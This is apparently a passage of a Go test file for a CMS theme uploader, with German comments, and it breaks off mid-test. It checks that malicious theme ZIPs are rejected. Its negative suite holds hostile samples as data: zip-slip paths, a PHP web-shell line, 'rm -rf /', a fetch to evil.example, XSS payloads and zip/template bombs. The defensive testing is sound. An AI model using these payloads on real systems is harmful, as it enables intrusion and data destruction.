package themes

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/rand"
	"database/sql"
	"encoding/hex"
	"hash/crc32"
	iofs "io/fs"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/julianirmler/styrixa-cms/internal/core"
)

// ---------- ZIP-Bau für Tests ----------

type zf struct {
	name string
	data []byte
	mode iofs.FileMode // 0 = 0644 bzw. Ordner
}

const goodDir = "testdata/good/weingut-klassik"

// goodFiles liest das Beispiel-Theme wie `zip -r weingut-klassik.zip
// weingut-klassik` es verpackt: mit Oberordner und Ordner-Einträgen.
func goodFiles(t *testing.T) []zf {
	t.Helper()
	var out []zf
	err := filepath.WalkDir(goodDir, func(p string, d iofs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(filepath.Dir(goodDir), p)
		rel = filepath.ToSlash(rel)
		if d.IsDir() {
			out = append(out, zf{name: rel + "/", mode: iofs.ModeDir | 0o755})
			return nil
		}
		b, err := os.ReadFile(p)
		out = append(out, zf{name: rel, data: b})
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func makeZip(t *testing.T, files []zf) []byte {
	t.Helper()
	var buf bytes.Buffer
	w := zip.NewWriter(&buf)
	for _, f := range files {
		h := &zip.FileHeader{Name: f.name, Method: zip.Deflate}
		mode := f.mode
		if mode == 0 {
			mode = 0o644
		}
		h.SetMode(mode)
		if strings.HasSuffix(f.name, "/") {
			h.Method = zip.Store
		}
		fw, err := w.CreateHeader(h)
		if err != nil {
			t.Fatal(err)
		}
		fw.Write(f.data)
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// with ersetzt (data != nil) oder entfernt (data == nil) Dateien relativ zum
// Theme-Ordner bzw. fügt sie hinzu.
func with(files []zf, edits map[string]string) []zf {
	out := []zf{}
	done := map[string]bool{}
	for _, f := range files {
		rel := strings.TrimPrefix(f.name, "weingut-klassik/")
		if v, ok := edits[rel]; ok {
			done[rel] = true
			if v == "\x00remove" {
				continue
			}
			f.data = []byte(v)
		}
		out = append(out, f)
	}
	keys := make([]string, 0, len(edits))
	for k := range edits {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		if !done[k] && edits[k] != "\x00remove" {
			out = append(out, zf{name: "weingut-klassik/" + k, data: []byte(edits[k])})
		}
	}
	return out
}

const remove = "\x00remove"

func allHas(string) bool { return true }

func hasExcept(missing string) func(string) bool {
	return func(id string) bool { return id != missing }
}

// ---------- Umgebung ----------

type env struct {
	t   *testing.T
	db  *sql.DB
	m   *module
	set core.SettingsStore
	h   http.Handler
	dir string
}

type page struct{}

func (page) ID() string                      { return "page" }
func (page) Requires() []string              { return nil }
func (page) Migrations() iofs.FS             { return nil }
func (page) Mount(*http.ServeMux, core.Deps) {}
func (page) AdminNav() []core.NavItem        { return nil }
func (page) PublicPage(_ context.Context, path string) (core.PublicPage, bool, error) {
	if path != "kontakt" && path != "" {
		return core.PublicPage{}, false, nil
	}
	return core.PublicPage{View: core.PublicView{Title: "Kontakt", Body: `<p class="stx-paragraph">Hallo</p>`, Path: "/" + path}}, true, nil
}

func newEnv(t *testing.T) *env {
	t.Helper()
	dir := t.TempDir()
	db, err := core.OpenDB(dir)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { db.Close() })
	m := &module{has: allHas}
	mods := []core.Module{m, page{}}
	ctx := context.Background()
	if err := core.Migrate(ctx, db, mods); err != nil {
		t.Fatal(err)
	}
	set := core.SettingsStore{DB: db}
	_ = set.Set(ctx, core.KeySiteTitle, "Weingut Huber")
	if _, err := db.Exec(`INSERT INTO core_users (email, password_hash, role) VALUES ('a@example.at', 'x', 'admin'), ('e@example.at', 'x', 'editor')`); err != nil {
		t.Fatal(err)
	}
	admin, err := core.NewAdmin(db, set, mods)
	if err != nil {
		t.Fatal(err)
	}
	public, err := core.NewPublic(set, mods)
	if err != nil {
		t.Fatal(err)
	}
	mux := http.NewServeMux()
	admin.Mount(mux)
	public.Mount(mux)
	m.Mount(mux, core.Deps{DB: db, Settings: set, Admin: admin, Public: public, DataDir: dir, Modules: mods})
	e := &env{t: t, db: db, m: m, set: set, dir: filepath.Join(dir, "themes")}
	e.h = core.SecurityHeaders(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/admin") {
			role := r.Header.Get("X-Test-Role")
			if role == "" {
				role = core.RoleAdmin
			}
			r = r.WithContext(core.WithUser(r.Context(), 1, role))
		}
		mux.ServeHTTP(w, r)
	}))
	return e
}

func (e *env) do(r *http.Request) *httptest.ResponseRecorder {
	w := httptest.NewRecorder()
	e.h.ServeHTTP(w, r)
	return w
}

func (e *env) get(path string, hdr ...string) *httptest.ResponseRecorder {
	r := httptest.NewRequest("GET", path, nil)
	for i := 0; i+1 < len(hdr); i += 2 {
		r.Header.Set(hdr[i], hdr[i+1])
	}
	return e.do(r)
}

func (e *env) form(path string, kv ...string) *httptest.ResponseRecorder {
	v := url.Values{}
	for i := 0; i+1 < len(kv); i += 2 {
		v.Set(kv[i], kv[i+1])
	}
	r := httptest.NewRequest("POST", path, strings.NewReader(v.Encode()))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	return e.do(r)
}

func (e *env) upload(file []byte, hdr ...string) *httptest.ResponseRecorder {
	var b bytes.Buffer
	mw := multipart.NewWriter(&b)
	fw, _ := mw.CreateFormFile("file", "theme.zip")
	fw.Write(file)
	mw.Close()
	r := httptest.NewRequest("POST", "/admin/themes/upload", &b)
	r.Header.Set("Content-Type", mw.FormDataContentType())
	for i := 0; i+1 < len(hdr); i += 2 {
		r.Header.Set(hdr[i], hdr[i+1])
	}
	return e.do(r)
}

// install prüft und installiert wie der Upload (ohne HTTP).
func (e *env) install(data []byte, has func(string) bool) error {
	p, err := checkZip(data, has, "v0.4.0")
	if err != nil {
		return err
	}
	_, err = e.m.st.install(context.Background(), p, 1)
	return err
}

// ---------- Abnahme: Gutfall und Negativ-Suite ----------

func TestGoodThemeAccepted(t *testing.T) {
	e := newEnv(t)
	files := goodFiles(t)
	// Wie aus dem Finder: __MACOSX wird ignoriert (Entscheidung 02.12.2026).
	files = append(files, zf{name: "__MACOSX/weingut-klassik/._theme.json", data: []byte{0, 5, 22, 7}})
	if err := e.install(makeZip(t, files), allHas); err != nil {
		t.Fatalf("Gutfall abgelehnt: %v", err)
	}
	for _, f := range []string{"theme.json", "templates/layout.html", "templates/partials/header.html", "assets/css/theme.css", "assets/fonts/inter-var.woff2"} {
		st, err := os.Stat(filepath.Join(e.dir, "weingut-klassik", "1.0.0", f))
		if err != nil {
			t.Fatalf("%s fehlt: %v", f, err)
		}
		if st.Mode().Perm() != 0o600 {
			t.Errorf("%s: Rechte %v", f, st.Mode().Perm())
		}
	}
	if _, err := os.Stat(filepath.Join(e.dir, "weingut-klassik", "1.0.0", "__MACOSX")); err == nil {
		t.Error("__MACOSX entpackt")
	}
	if ents, _ := os.ReadDir(filepath.Join(e.dir, "weingut-klassik")); len(ents) != 1 {
		t.Errorf("Reste im Theme-Ordner: %v", ents)
	}
	// Gleiche Version noch einmal → abgelehnt.
	if err := e.install(makeZip(t, goodFiles(t)), allHas); err == nil || !strings.Contains(err.Error(), "Version in theme.json erhöhen") {
		t.Errorf("doppelte Version: %v", err)
	}
	// Ohne Oberordner (theme.json in der Wurzel) geht es auch.
	var flat []zf
	for _, f := range with(goodFiles(t), map[string]string{"theme.json": strings.Replace(readGood(t, "theme.json"), `"1.0.0"`, `"1.0.1"`, 1)}) {
		if f.name == "weingut-klassik/" {
			continue
		}
		f.name = strings.TrimPrefix(f.name, "weingut-klassik/")
		flat = append(flat, f)
	}
	if err := e.install(makeZip(t, flat), allHas); err != nil {
		t.Errorf("ZIP ohne Oberordner: %v", err)
	}
}

// Das Beispiel-Theme mit dem echten zip-Befehl verpackt, genau wie im Skill
// (§ 9): zip -rq <id>-<version>.zip <id> -x '*/.*'
func TestSkillZipCommand(t *testing.T) {
	if _, err := exec.LookPath("zip"); err != nil {
		t.Skip("zip nicht installiert")
	}
	out := filepath.Join(t.TempDir(), "weingut-klassik-1.0.0.zip")
	cmd := exec.Command("zip", "-rq", out, "weingut-klassik", "-x", "*/.*")
	cmd.Dir = filepath.Dir(goodDir)
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("zip: %v\n%s", err, b)
	}
	data, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	e := newEnv(t)
	w := e.upload(data)
	if w.Code != http.StatusCreated {
		t.Fatalf("Upload: %d %s", w.Code, w.Body)
	}
}

func readGood(t *testing.T, rel string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(goodDir, rel))
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func randomHex(t *testing.T, n int) string {
	b := make([]byte, n/2)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func TestNegativeSuite(t *testing.T) {
	e := newEnv(t)
	good := goodFiles(t)
	tj := readGood(t, "theme.json")
	layout := readGood(t, "templates/layout.html")
	raw := func(files ...zf) []zf { return append(append([]zf{}, good...), files...) }
	many := func(n int) []zf {
		out := append([]zf{}, good...)
		for i := 0; i < n; i++ {
			out = append(out, zf{name: "weingut-klassik/assets/img/p" + strings.Repeat("0", 3-len(itoa(i))) + itoa(i) + ".txt", data: []byte("x")})
		}
		return out
	}

	for _, tc := range []struct {
		name  string
		files []zf
		has   func(string) bool
		msg   string
	}{
		// Pfade
		{"Zip-Slip ../", raw(zf{name: "weingut-klassik/../../evil.css", data: []byte("x")}), nil, "Zip-Slip"},
		{"Zip-Slip in der Mitte", raw(zf{name: "weingut-klassik/assets/../../../x.css", data: []byte("x")}), nil, "Zip-Slip"},
		{"absoluter Pfad", raw(zf{name: "/etc/passwd.txt", data: []byte("x")}), nil, "absolute Pfade"},
		{"Laufwerk", raw(zf{name: "C:/temp/x.css", data: []byte("x")}), nil, "absolute Pfade"},
		{"Backslash", raw(zf{name: `weingut-klassik\..\x.css`, data: []byte("x")}), nil, "Backslash"},
		{"Symlink", raw(zf{name: "weingut-klassik/assets/css/link.css", data: []byte("/etc/passwd"), mode: iofs.ModeSymlink | 0o777}), nil, "symbolischer Link"},
		{".DS_Store", raw(zf{name: "weingut-klassik/.DS_Store", data: []byte("x")}), nil, "versteckte Dateien"},
		{".htaccess", raw(zf{name: "weingut-klassik/assets/.htaccess", data: []byte("Options +ExecCGI")}), nil, "versteckte Dateien"},
		{".git", raw(zf{name: "weingut-klassik/.git/config", data: []byte("x")}), nil, "versteckte Dateien"},
		{"Sonderzeichen", raw(zf{name: "weingut-klassik/assets/css/a b.css", data: []byte("x")}), nil, "Datei- und Ordnernamen"},
		{"doppelt (Groß/Klein)", raw(zf{name: "weingut-klassik/assets/css/Theme.css", data: []byte("x")}), nil, "doppelt"},
		// Dateitypen und Struktur
		{"PHP", with(good, map[string]string{"assets/x.php": "<?php system($_GET['c']);"}), nil, "Dateityp nicht erlaubt"},
		{"EXE", with(good, map[string]string{"assets/tool.exe": "MZ"}), nil, "Dateityp nicht erlaubt"},
		{"ELF als JS", with(good, map[string]string{"assets/js/x.js": "\x7fELF\x02\x01"}), nil, "ausführbare Datei"},
		{"Shebang", with(good, map[string]string{"assets/js/x.js": "#!/bin/sh\nrm -rf /"}), nil, "ausführbare Datei"},
		{"PNG falsch", with(good, map[string]string{"assets/img/x.png": "<svg onload=alert(1)>"}), nil, "Inhalt passt nicht"},
		{"WOFF2 falsch", with(good, map[string]string{"assets/fonts/inter-var.woff2": "nope"}), nil, "Inhalt passt nicht"},
		{"kein UTF-8", with(good, map[string]string{"assets/css/x.css": "\xff\xfe"}), nil, "UTF-8"},
		{"falscher Ort", with(good, map[string]string{"scripts/x.js": "1"}), nil, "Theme-Struktur"},
		{"CSS in templates", with(good, map[string]string{"templates/x.css": "a{}"}), nil, "nur .html"},
		{"HTML in assets", with(good, map[string]string{"assets/x.html": "<p>"}), nil, "HTML gehört nach templates/"},
		{"theme.css fehlt", with(good, map[string]string{"assets/css/theme.css": remove}), nil, "assets/css/theme.css fehlt"},
		{"page.html fehlt", with(good, map[string]string{"templates/page.html": remove}), nil, "templates/page.html fehlt"},
		// Größen
		{"501 Dateien", many(maxFiles + 1 - fileCount(good)), nil, "mehr als 500 Dateien"},
		{"über 20 MB entpackt", with(good, map[string]string{"assets/a.txt": randomHex(t, 11<<20), "assets/b.txt": randomHex(t, 10<<20)}), nil, "größer als 20 MB"},
		{"Zip-Bombe", with(good, map[string]string{"assets/bomb.txt": strings.Repeat("0", 8<<20)}), nil, "Zip-Bombe"},
		// externe Ressourcen und Skripte
		{"Google Fonts im CSS", with(good, map[string]string{"assets/css/theme.css": "@import url(https://fonts.googleapis.com/css2?family=Inter);"}), nil, "externe Adresse"},
		{"CDN-Skript", with(good, map[string]string{"templates/partials/footer.html": `<script src="https://cdn.example.com/x.js"></script>`}), nil, "externe Adresse"},
		{"protokoll-relativ", with(good, map[string]string{"templates/partials/footer.html": `<img src="//tracker.example/p.gif" alt="">`}), nil, "externe Adresse"},
		{"protokoll-relativ im CSS", with(good, map[string]string{"assets/css/theme.css": `body{background:url( '//evil.example/a.png')}`}), nil, "externe Adresse"},
		{"fetch im JS", with(good, map[string]string{"assets/js/menu.js": `fetch("https://evil.example/collect")`}), nil, "externe Adresse"},
		{"iframe", with(good, map[string]string{"templates/partials/footer.html": `<iframe src="https://maps.example/embed"></iframe>`}), nil, "externe Adresse"},
		{"onclick im Template", with(good, map[string]string{"templates/partials/footer.html": `<button onclick="x()">x</button>`}), nil, "Inline-Event-Handler „onclick=“"},
		{"onload groß", with(good, map[string]string{"templates/page.html": `{{ define "content" }}<img src="/a.png" ONLOAD = "x()">{{ end }}`}), nil, "Inline-Event-Handler"},
		{"javascript:", with(good, map[string]string{"templates/partials/footer.html": `<a href="javascript:alert(1)">x</a>`}), nil, "javascript:"},
		{"Inline-Skript", with(good, map[string]string{"templates/partials/footer.html": `<script>alert(1)</script>`}), nil, "Inline-Skripte"},
		{"Skript in SVG", with(good, map[string]string{"assets/img/hero.svg": `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`}), nil, "<script> in SVG"},
		{"onload in SVG", with(good, map[string]string{"assets/img/hero.svg": `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>`}), nil, "Inline-Event-Handler"},
		{"foreignObject in SVG", with(good, map[string]string{"assets/img/hero.svg": `<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><p>x</p></foreignObject></svg>`}), nil, "foreignObject"},
		{"externes Bild in SVG", with(good, map[string]string{"assets/img/hero.svg": `<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/x.png"/></svg>`}), nil, "externe Adresse"},
		// Templates
		{"stx:foot fehlt", with(good, map[string]string{"templates/layout.html": strings.Replace(layout, `{{ template "stx:foot" . }}`, "", 1)}), nil, `Pflicht-Hook {{ template "stx:foot" . }} fehlt`},
		{"stx:head nur im Kommentar", with(good, map[string]string{"templates/layout.html": strings.Replace(layout, `{{ template "stx:head" . }}`, `{{/* template "stx:head" . */}}`, 1)}), nil, `Pflicht-Hook {{ template "stx:head" . }} fehlt`},
		{"content fehlt", with(good, map[string]string{"templates/layout.html": strings.Replace(layout, `{{ block "content" . }}{{ end }}`, "", 1)}), nil, `Pflicht-Hook {{ block "content" . }}`},
		{"stx:head überschrieben", with(good, map[string]string{"templates/partials/footer.html": `{{ define "stx:head" }}<script src="/x.js"></script>{{ end }}`}), nil, "reserviert"},
		{"Syntaxfehler", with(good, map[string]string{"templates/page.html": `{{ define "content" }}{{ if }}{{ end }}`}), nil, "templates/page.html"},
		{"unbekanntes Feld im Probelauf", with(good, map[string]string{"templates/page.html": `{{ define "content" }}{{ .Page.Geheim }}{{ end }}`}), nil, "Probelauf"},
		{"unbekannte Asset-Datei", with(good, map[string]string{"templates/home.html": `{{ define "content" }}<img src="{{ asset "img/fehlt.png" }}" alt="">{{ end }}`}), nil, "assets/img/fehlt.png"},
		{"Partial fehlt", with(good, map[string]string{"templates/partials/header.html": remove}), nil, "partials/header.html"},
		{"Template-Bombe", with(good, map[string]string{"templates/partials/footer.html": bombTemplate()}), nil, "Ausgabe über 2 MB"},
		// theme.json
		{"JSON kaputt", with(good, map[string]string{"theme.json": `{"schema": 1,`}), nil, "theme.json ist ungültig"},
		{"JSON unbekanntes Feld", with(good, map[string]string{"theme.json": strings.Replace(tj, `"schema": 1,`, `"schema": 1, "php": true,`, 1)}), nil, `unbekanntes Feld "php"`},
		{"JSON falscher Typ", with(good, map[string]string{"theme.json": strings.Replace(tj, `"schema": 1`, `"schema": "1"`, 1)}), nil, "falschen Typ"},
		{"Schema 2", with(good, map[string]string{"theme.json": strings.Replace(tj, `"schema": 1`, `"schema": 2`, 1)}), nil, "„schema“ muss 1"},
		{"ID ≠ Ordner", with(good, map[string]string{"theme.json": strings.Replace(tj, `"id": "weingut-klassik"`, `"id": "anderes"`, 1)}), nil, "Ordnernamen"},
		{"ID mit Pfad", with(good, map[string]string{"theme.json": strings.Replace(tj, `"id": "weingut-klassik"`, `"id": "../x"`, 1)}), nil, "„id“ nur"},
		{"Version kein SemVer", with(good, map[string]string{"theme.json": strings.Replace(tj, `"1.0.0"`, `"1.0"`, 1)}), nil, "SemVer"},
		{"Name mit HTML", with(good, map[string]string{"theme.json": strings.Replace(tj, `"Weingut Klassik"`, `"<b>X</b>"`, 1)}), nil, "„name“"},
		{"Typ unbekannt", with(good, map[string]string{"theme.json": strings.Replace(tj, `"website"`, `"blog"`, 1)}), nil, "„type“"},
		{"Kontrast", with(good, map[string]string{"theme.json": strings.Replace(tj, `"on-primary": "#FFFFFF"`, `"on-primary": "#6B1A2E"`, 1)}), nil, "Kontrast zu gering"},
		{"Farbe mit CSS", with(good, map[string]string{"theme.json": strings.Replace(tj, `"#B08D57"`, `"red;}body{x"`, 1)}), nil, "#RRGGBB"},
		{"Schrift mit CSS", with(good, map[string]string{"theme.json": strings.Replace(tj, `'Inter', system-ui, sans-serif`, `x;}</style><script>`, 1)}), nil, "Schrift „body“"},
		{"Radius zu groß", with(good, map[string]string{"theme.json": strings.Replace(tj, `"6px"`, `"999px"`, 1)}), nil, "Eckenradius"},
		{"Schriftdatei fehlt", with(good, map[string]string{"assets/fonts/inter-var.woff2": remove}), nil, "Datei assets/fonts/inter-var.woff2 fehlt"},
		{"Modul fehlt", good, hasExcept("design"), "Modul „design“"},
		{"Shop ohne Shop-Modul", with(good, map[string]string{"theme.json": strings.Replace(strings.Replace(tj, `"website"`, `"shop"`, 1), `["design"]`, `["design", "shop", "media"]`, 1)}), hasExcept("shop"), "Modul „shop“"},
		{"Shop ohne Templates", with(good, map[string]string{"theme.json": strings.Replace(strings.Replace(tj, `"website"`, `"shop"`, 1), `["design"]`, `["design", "shop", "media"]`, 1)}), nil, "templates/shop/product.html fehlt"},
		{"CMS zu alt", with(good, map[string]string{"theme.json": strings.Replace(tj, `">=0.1.0"`, `">=9.0.0"`, 1)}), nil, "STYRIXA CMS 9.0.0 oder neuer"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			has := tc.has
			if has == nil {
				has = allHas
			}
			err := e.install(makeZip(t, tc.files), has)
			if err == nil {
				t.Fatalf("angenommen, erwartet: %q", tc.msg)
			}
			var ie inputError
			if !errorsAs(err, &ie) {
				t.Fatalf("kein inputError: %v", err)
			}
			if !strings.Contains(err.Error(), tc.msg) {
				t.Errorf("Meldung %q, erwartet %q", err, tc.msg)
			}
		})
	}
	// Nichts davon hat Spuren hinterlassen.
	if ents, _ := os.ReadDir(e.dir); len(ents) > 1 {
		t.Errorf("Reste im Datenordner: %v", ents)
	}
	if ents, _ := os.ReadDir(filepath.Join(e.dir, "weingut-klassik")); len(ents) != 0 {
		t.Errorf("Reste im Theme-Ordner: %v", ents)
	}
	var n int
	e.db.QueryRow(`SELECT COUNT(*) FROM themes_installed`).Scan(&n)
	if n != 0 {
		t.Errorf("%d Zeilen gespeichert", n)
	}
}

func fileCount(files []zf) int {
	n := 0
	for _, f := range files {
		if !strings.HasSuffix(f.name, "/") {
			n++
		}
	}
	return n
}

func bombTemplate() string {
	// a0 ruft a1 zweimal auf, a1 a2 … – 2^24 Ausgaben.
	var b strings.Builder
	for i := 0; i < 24; i++ {
		b.WriteString(`{{ define "b` + itoa(i) + `" }}{{ template "b` + itoa(i+1) + `" }}{{ template "b` + itoa(i+1) + `" }}{{ end }}`)
	}
	b.WriteString(`{{ define "b24" }}xxxxxxxx{{ end }}<footer>{{ template "b0" }}</footer>`)
	return b.String()
}

func itoa(i int) string {
	if i < 10 {
		return string(rune('0' + i))
	}
	return itoa(i/10) + string(rune('0'+i%10))
}

func errorsAs(err error, target *inputError) bool {
	ie, ok := err.(inputError)
	if ok {
		*target = ie
	}
	return ok
}

// Kein ZIP, verschlüsselt, Größenangabe gelogen.
func TestBrokenArchives(t *testing.T) {
	e := newEnv(t)
	if err := e.install([]byte("PK\x03\x04kaputt"), allHas); err == nil || !strings.Contains(err.Error(), "Keine gültige ZIP-Datei") {
		t.Errorf("kaputtes ZIP: %v", err)
	}

	// Eintrag mit falscher (zu kleiner) Größenangabe im Header.
	var buf bytes.Buffer
	w := zip.NewWriter(&buf)
	for _, f := range goodFiles(t) {
		if f.name == "weingut-klassik/README.md" {
			data := []byte(strings.Repeat("A", 200))
			h := &zip.FileHeader{Name: f.name, Method: zip.Store, CRC32: crc32.ChecksumIEEE(data),
				CompressedSize64: uint64(len(data)), UncompressedSize64: 10}
			h.SetMode(0o644)
			fw, err := w.CreateRaw(h)
			if err != nil {
				t.Fatal(err)
			}
			fw.Write(data)
			continue
		}
		h := &zip.FileHeader{Name: f.name, Method: zip.Deflate}
		h.SetMode(0o644)
		if f.mode != 0 {
			h.SetMode(f.mode)
		}
		fw, _ := w.CreateHeader(h)
		fw.Write(f.data)
	}
	w.Close()
	if err := e.install(buf.Bytes(), allHas); err == nil || !(strings.Contains(err.Error(), "Größenangabe") || strings.Contains(err.Error(), "beschädigt")) {
		t.Errorf("falsche Größenangabe: %v", err)
	}

	// Über 20 MB komprimiert → abgelehnt, ohne zu entpacken.
	if _, err := checkZip(make([]byte, maxZipBytes+1), allHas, "dev"); err == nil || !strings.Contains(err.Error(), "zu groß") {
		t.Errorf("zu großes ZIP: %v", err)
	}
}

func TestParseVersion(t *testing.T) {
	for in, want := range map[string]bool{"v0.4.0": true, "0.4.0-3-gabc": true, "dev": false, "v1": false} {
		if _, ok := parseVersion(in); ok != want {
			t.Errorf("%s: %v", in, ok)
		}
	}
	// dev erlaubt jede Mindestversion.
	tj := strings.Replace(readGood(t, "theme.json"), `">=0.1.0"`, `">=9.0.0"`, 1)
	if _, err := checkZip(makeZip(t, with(goodFiles(t), map[string]string{"theme.json": tj})), allHas, "dev"); err != nil {
		t.Errorf("dev: %v", err)
	}
}

// ---------- Aktivieren, Rollback, Auslieferung ----------

func version(t *testing.T, v string, extra map[string]string) []byte {
	t.Helper()
	edits := map[string]string{"theme.json": strings.Replace(readGood(t, "theme.json"), `"1.0.0"`, `"`+v+`"`, 1)}
	for k, x := range extra {
		edits[k] = x
	}
	return makeZip(t, with(goodFiles(t), edits))
}

func TestActivateRollbackServe(t *testing.T) {
	e := newEnv(t)
	builtin := e.get("/kontakt").Body.String()
	if strings.Contains(builtin, "weingut-klassik") {
		t.Fatal("Theme aktiv ohne Aktivierung")
	}

	// Upload über HTTP; nur Admins.
	if w := e.upload(version(t, "1.0.0", nil), "X-Test-Role", core.RoleEditor); w.Code != http.StatusForbidden {
		t.Errorf("Upload als Editor: %d", w.Code)
	}
	if w := e.upload(version(t, "1.0.0", nil)); w.Code != http.StatusCreated {
		t.Fatalf("Upload: %d %s", w.Code, w.Body)
	}
	if w := e.upload([]byte("kein zip")); w.Code != http.StatusBadRequest || !strings.Contains(w.Body.String(), "Keine gültige ZIP-Datei") {
		t.Errorf("ungültiger Upload: %d %s", w.Code, w.Body)
	}
	if strings.Contains(e.get("/kontakt").Body.String(), "weingut-klassik") {
		t.Fatal("Theme nach Upload schon aktiv")
	}

	// Aktivieren → Theme-Layout, Partials, Seite, Asset-URL, Hooks.
	if w := e.form("/admin/themes/activate", "theme", "weingut-klassik@1.0.0"); w.Code != http.StatusSeeOther {
		t.Fatalf("Aktivieren: %d %s", w.Code, w.Body)
	}
	page := e.get("/kontakt").Body.String()
	for _, want := range []string{`data-theme="weingut-klassik"`, `data-theme-page="page"`, `class="site-header"`, `class="site-footer"`,
		`href="/theme/weingut-klassik/1.0.0/css/theme.css"`, `<title>Kontakt – Weingut Huber</title>`, `<p class="stx-paragraph">Hallo</p>`} {
		if !strings.Contains(page, want) {
			t.Errorf("Seite ohne %q:\n%s", want, page)
		}
	}
	if home := e.get("/").Body.String(); !strings.Contains(home, `data-theme-page="home"`) || !strings.Contains(home, "/theme/weingut-klassik/1.0.0/img/hero.svg") {
		t.Errorf("Startseite nicht aus home.html:\n%s", home)
	}
	if nf := e.get("/gibt-es-nicht"); nf.Code != 404 || !strings.Contains(nf.Body.String(), `data-theme-page="404"`) {
		t.Errorf("404: %d\n%s", nf.Code, nf.Body)
	}

	// Auslieferung
	w := e.get("/theme/weingut-klassik/1.0.0/css/theme.css")
	h := w.Header()
	if w.Code != 200 || h.Get("Content-Type") != "text/css; charset=utf-8" || h.Get("X-Content-Type-Options") != "nosniff" ||
		h.Get("Content-Security-Policy") != "default-src 'none'; sandbox" || !strings.Contains(h.Get("Cache-Control"), "immutable") {
		t.Errorf("CSS: %d %v", w.Code, h)
	}
	if w := e.get("/theme/weingut-klassik/1.0.0/img/hero.svg"); w.Header().Get("Content-Security-Policy") != "default-src 'none'; style-src 'unsafe-inline'; sandbox" ||
		w.Header().Get("Content-Type") != "image/svg+xml" {
		t.Errorf("SVG: %v", w.Header())
	}
	if w := e.get("/theme/weingut-klassik/1.0.0/fonts/inter-var.woff2", "Range", "bytes=0-3"); w.Code != http.StatusPartialContent || w.Body.String() != "wOF2" {
		t.Errorf("Range: %d %q", w.Code, w.Body)
	}
	for _, p := range []string{
		"/theme/weingut-klassik/1.0.0/../templates/layout.html",
		"/theme/weingut-klassik/1.0.0/%2e%2e/theme.json",
		"/theme/weingut-klassik/1.0.0/..%2ftheme.json",
		"/theme/weingut-klassik/1.0.0/css/fehlt.css",
		"/theme/weingut-klassik/9.9.9/css/theme.css",
		"/theme/anderes/1.0.0/css/theme.css",
		"/theme/weingut-klassik/1.0.0/x.html",
	} {
		if w := e.get(p); w.Code == 200 || strings.Contains(w.Body.String(), "stx:head") || strings.Contains(w.Body.String(), `"schema"`) {
			t.Errorf("%s: %d", p, w.Code)
		}
	}

	// Version 1.1.0, aktivieren → 1.0.0 ist das Rollback-Ziel und nicht löschbar.
	if w := e.upload(version(t, "1.1.0", map[string]string{"templates/page.html": `{{ define "content" }}<article data-theme-page="v11">{{ .Page.Content }}</article>{{ end }}`})); w.Code != http.StatusCreated {
		t.Fatalf("Upload 1.1.0: %d %s", w.Code, w.Body)
	}
	e.form("/admin/themes/activate", "theme", "weingut-klassik@1.1.0")
	if !strings.Contains(e.get("/kontakt").Body.String(), `data-theme-page="v11"`) {
		t.Fatal("Wechsel zur Laufzeit wirkt nicht")
	}
	if w := e.form("/admin/themes/delete", "theme", "weingut-klassik@1.0.0"); w.Code != 400 || !strings.Contains(w.Body.String(), "Rollback") {
		t.Errorf("vorheriges gelöscht: %d", w.Code)
	}
	if w := e.form("/admin/themes/delete", "theme", "weingut-klassik@1.1.0"); w.Code != 400 || !strings.Contains(w.Body.String(), "aktive Theme") {
		t.Errorf("aktives gelöscht: %d", w.Code)
	}

	// Rollback mit einem Klick – und wieder zurück.
	e.form("/admin/themes/rollback")
	if p := e.get("/kontakt").Body.String(); !strings.Contains(p, `data-theme-page="page"`) {
		t.Errorf("Rollback auf 1.0.0 wirkt nicht:\n%s", p)
	}
	e.form("/admin/themes/rollback")
	if !strings.Contains(e.get("/kontakt").Body.String(), `data-theme-page="v11"`) {
		t.Error("Rollback zurück auf 1.1.0 wirkt nicht")
	}

	// Eingebautes Layout, dann Rollback zurück zum Theme.
	e.form("/admin/themes/builtin")
	if p := e.get("/kontakt").Body.String(); strings.Contains(p, "weingut-klassik") {
		t.Errorf("Design-Vorlage erwartet:\n%s", p)
	}
	e.form("/admin/themes/rollback")
	if !strings.Contains(e.get("/kontakt").Body.String(), `data-theme-page="v11"`) {
		t.Error("Rollback von der Vorlage zum Theme wirkt nicht")
	}

	// Admin-Seite: Liste, Screenshot, Editor gesperrt.
	admin := e.get("/admin/themes")
	if admin.Code != 200 || !strings.Contains(admin.Body.String(), `data-styrixa-template="themes-home"`) || !strings.Contains(admin.Body.String(), "Rollback auf") {
		t.Errorf("Admin: %d\n%s", admin.Code, admin.Body)
	}
	if w := e.get("/admin/themes/weingut-klassik/1.0.0/screenshot"); w.Code != 200 || w.Header().Get("Content-Type") != "image/webp" {
		t.Errorf("Screenshot: %d %v", w.Code, w.Header())
	}
	for _, r := range []*http.Request{
		httptest.NewRequest("GET", "/admin/themes", nil),
		httptest.NewRequest("POST", "/admin/themes/rollback", nil),
		httptest.NewRequest("POST", "/admin/themes/builtin", nil),
	} {
		r.Header.Set("X-Test-Role", core.RoleEditor)
		if w := e.do(r); w.Code != http.StatusForbidden {
			t.Errorf("%s %s als Editor: %d", r.Method, r.URL.Path, w.Code)
		}
	}

	// Löschen einer nicht verwendeten Version entfernt Zeile und Ordner.
	e.form("/admin/themes/activate", "theme", "weingut-klassik@1.0.0") // aktiv 1.0.0, vorher 1.1.0
